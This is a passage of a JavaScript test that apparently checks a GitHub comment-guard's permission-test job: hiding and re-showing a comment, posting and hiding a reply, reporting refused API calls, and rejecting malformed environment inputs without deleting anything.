  ['the permission test\'s job: hide and show the comment, one reply hidden as outdated, each answer in the summary, nothing deleted', async () => {
    const run = async (options, env = TEST_ENV) => {
      const s = stand(options)
      await permissionTest({ github: s.github, context: dispatch(TEST_URL_OK), core: s.core, job: 'issues: write alone', env })
      return s
    }
    const all = await run({})
    assert.deepEqual(all.names(), ['minimizeComment', 'unminimizeComment', 'issues.createComment', 'minimizeComment'])
    assert.deepEqual(all.calls[0][1], { id: 'IC_owner01', classifier: 'SPAM' })
    assert.deepEqual(all.calls[1][1], { id: 'IC_owner01' })
    assert.deepEqual(all.calls[2][1], { ...REPO, issue_number: 9, body: testReplyBody('issues: write alone') })
    assert.deepEqual(all.calls[3][1], { id: 'IC_reply01', classifier: 'OUTDATED' })
    assert.ok(all.calls[2][1].body.startsWith(`${TEST_MARKER}\nThis is the comment guard's permission test, from its job with issues: write alone.`))
    assert.ok(!all.calls[2][1].body.includes('@'))
    assert.deepEqual(all.summary.slice(2), ['hide the comment (SPAM) | allowed', 'show the comment again | allowed', 'post the reply | allowed', 'hide the reply (OUTDATED) | allowed'])
    assert.deepEqual(all.failed, [])
    const refused = [403, 'Resource not accessible by integration']
    const noHide = await run({ fail: { minimizeComment: refused } })
    assert.deepEqual(noHide.names(), ['minimizeComment', 'issues.createComment', 'minimizeComment'])
    assert.match(noHide.summary.join('\n'), /hide the comment \(SPAM\) \| refused: 403 Resource not accessible by integration\nshow the comment again \| not tried: it was not hidden/)
    assert.deepEqual(noHide.failed, ['permission test: its reply is still in view; hide it by hand'])
    const noReply = await run({ fail: { 'issues.createComment': refused } })
    assert.deepEqual(noReply.names(), ['minimizeComment', 'unminimizeComment', 'issues.createComment'])
    assert.match(noReply.summary.join('\n'), /hide the reply \(OUTDATED\) \| not tried: there is no reply/)
    assert.deepEqual(noReply.failed, [])
    const stuck = await run({ fail: { unminimizeComment: [502, 'Bad Gateway'] } })
    assert.deepEqual(stuck.failed, ['permission test: the comment is still hidden; show it again by hand'])
    const outdatedRefused = await run({ fail: { minimizeComment: args => (args.classifier === 'OUTDATED' ? refused : undefined) } })
    assert.deepEqual(outdatedRefused.names(), ['minimizeComment', 'unminimizeComment', 'issues.createComment', 'minimizeComment'])
    assert.deepEqual(outdatedRefused.failed, ['permission test: its reply is still in view; hide it by hand'])
    for (const env of [{}, { GUARD_TEST_COMMENT: 'IC x', GUARD_TEST_THREAD: '9' }, { GUARD_TEST_COMMENT: 'IC_owner01', GUARD_TEST_THREAD: '9; 10' }]) {
      const bad = await run({}, env)
      assert.deepEqual(bad.names(), [], JSON.stringify(env))
      assert.equal(bad.failed.length, 1)
    }
    for (const s of [all, noHide, noReply, stuck, outdatedRefused]) assert.ok(s.names().every(name => !/delete|remove/i.test(name)))
  }],
]
